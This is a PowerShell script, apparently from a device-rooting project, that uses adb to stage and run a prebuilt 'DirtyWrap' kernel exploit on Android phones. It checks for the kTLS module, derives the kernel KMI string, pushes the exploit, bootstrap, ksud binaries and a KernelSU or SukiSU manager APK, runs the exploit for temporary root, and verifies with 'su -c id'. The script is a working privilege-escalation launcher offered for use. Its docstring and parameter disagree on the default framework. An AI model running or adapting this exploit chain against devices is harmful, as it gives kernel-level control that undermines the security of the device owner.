<#
.SYNOPSIS
  DWRoot one-shot temporary root for DirtyWrap-vulnerable Android devices.
  Supports SukiSU Nova (default) or KernelSU, USB or wireless adb.

.EXAMPLE
  .\dwroot-cli.ps1                          # default device, SukiSU Nova
  .\dwroot-cli.ps1 -Framework kernelsu     # use KernelSU instead
  .\dwroot-cli.ps1 -Wireless 192.168.1.5:38217  # wireless adb target
#>
param(
    [string]$Serial,
    [string]$Wireless,
    [ValidateSet('sukisu','kernelsu')][string]$Framework = 'kernelsu',
    [string]$DeviceDir = '/data/local/tmp/dwroot',
    [switch]$ProbeOnly,
    [switch]$Kpm
)
$ErrorActionPreference = 'Stop'
$repo = Split-Path -Parent $PSScriptRoot

function Adb([string[]]$cmd) {
    $args = @()
    if ($Serial) { $args += @('-s', $Serial) } else { $args += @('-d') }
    $args += $cmd
    $out = & adb @args 2>&1
    return $out
}

if ($Wireless) {
    Write-Host "[*] connecting wireless adb $Wireless ..."
    adb connect $Wireless | Out-Null
    if (-not $Serial) { $Serial = $Wireless }
}

$serialLine = Adb @('shell','echo','ok')
if ($LASTEXITCODE -ne 0) { throw "adb device not reachable" }

$manager = if ($Framework -eq 'sukisu') { 'com.sukisu.nova' } else { 'me.weishu.kernelsu' }

Write-Host "[*] device info:"
Adb @('shell','uname -a')
Adb @('shell','getprop','ro.product.model')

Write-Host "[*] checking kTLS availability (DirtyWrap engine)..."
$tls = Adb @('shell',"grep -qw tls /proc/modules && echo yes || echo no")
if ($tls -match 'no') {
    Write-Warning "tls module not loaded; DirtyWrap may not work on this device (try anyway)"
}

$kmi = (Adb @('shell','uname -r')) -replace '.*-android','android'
$kmi = ($kmi -replace '\-[^-]*$','') -replace '-','-',1
# normalize e.g. 6.6.118-android15-8-... -> android15-6.6
if ($kmi -notmatch '^android\d+\-\d+\.\d+$') {
    $rel = (Adb @('shell','uname -r')).Trim()
    if ($rel -match '(\d+)\.(\d+)\.\d+-android(\d+)') {
        $kmi = "android$($Matches[3])-$($Matches[1]).$($Matches[2])"
    } else { $kmi = 'android15-6.6' }
}
Write-Host "[*] KMI: $kmi, manager: $manager"

Write-Host "[*] staging files..."
Adb @('shell',"mkdir -p $DeviceDir")
$built = Join-Path $repo 'device'
$bins = Join-Path $repo 'app/src/main/jniLibs/arm64-v8a'
$ksud = if ($Framework -eq 'sukisu') { 'libksud_suki.so' } else { 'libksud_ksu.so' }
$apk = if ($Framework -eq 'sukisu') { 'SukiSU.apk' } else { 'KernelSU.apk' }

$dwrootBin = Join-Path $built 'prebuilt/dwroot'
if (-not (Test-Path $dwrootBin)) { $dwrootBin = Join-Path $built 'dwroot' }
if (-not (Test-Path $dwrootBin)) { $dwrootBin = Join-Path $bins 'libdwroot.so' }
$bootBin = Join-Path $built 'prebuilt/bootstrap'
if (-not (Test-Path $bootBin)) { $bootBin = Join-Path $built 'bootstrap' }
if (-not (Test-Path $bootBin)) { $bootBin = Join-Path $bins 'libbootstrap.so' }

if ($ProbeOnly) {
    Adb @('shell',"mkdir -p $DeviceDir") | Out-Null
    Adb @('push', $dwrootBin, "$DeviceDir/dwroot") | Out-Null
    Adb @('shell',"chmod 755 $DeviceDir/dwroot") | Out-Null
    Write-Host '[*] engine probe:'
    Adb @('shell',"$DeviceDir/dwroot --probe")
    return
}

Adb @('push', $dwrootBin, "$DeviceDir/dwroot") | Out-Null
Adb @('push', $bootBin, "$DeviceDir/bootstrap") | Out-Null
Adb @('push', (Join-Path $built 'ksud'), "$DeviceDir/ksud") -ErrorAction SilentlyContinue | Out-Null
if ($LASTEXITCODE -ne 0 -or -not (Adb @('shell',"ls $DeviceDir/ksud"))) {
    Adb @('push', (Join-Path $bins $ksud), "$DeviceDir/ksud") | Out-Null
}
Adb @('push', (Join-Path $repo "app/src/main/assets/$apk"), "$DeviceDir/$apk") | Out-Null
Adb @('push', (Join-Path $repo 'device/root.sh'), "$DeviceDir/root.sh") | Out-Null
Adb @('shell',"chmod 755 $DeviceDir/dwroot $DeviceDir/bootstrap $DeviceDir/ksud") | Out-Null
Adb @('shell',"printf 'su_manager=$manager\nkmi=$kmi\nallow_shell=1\nsoft_reboot=0\ndisable_modules=0\n' > $DeviceDir/dwroot.conf") | Out-Null
if ($Kpm) {
    $kpmKo = Join-Path $repo 'device/prebuilt/kpm-android15-6.6.ko'
    if (-not (Test-Path $kpmKo)) { throw "KPM module not found: $kpmKo" }
    Write-Host '[*] KPM enabled: loading KPM build of kernelsu.ko directly (no stock late-load)'
    Adb @('push', $kpmKo, "$DeviceDir/kpm.ko") | Out-Null
    Adb @('shell',"printf 'kpm=1\n' >> $DeviceDir/dwroot.conf") | Out-Null
}

Write-Host "[*] running exploit (this can take a few minutes, page-cache writes are probabilistic)..."
Adb @('shell',"$DeviceDir/dwroot $DeviceDir $manager")

Write-Host "[*] verify:"
Adb @('shell','/system/bin/su -c id')
Write-Host "[*] manager packages:"
Adb @('shell',"pm list packages | grep -E 'sukisu|kernelsu'")
Write-Host "[+] Done. Root persists until next reboot; re-run this script after reboot."
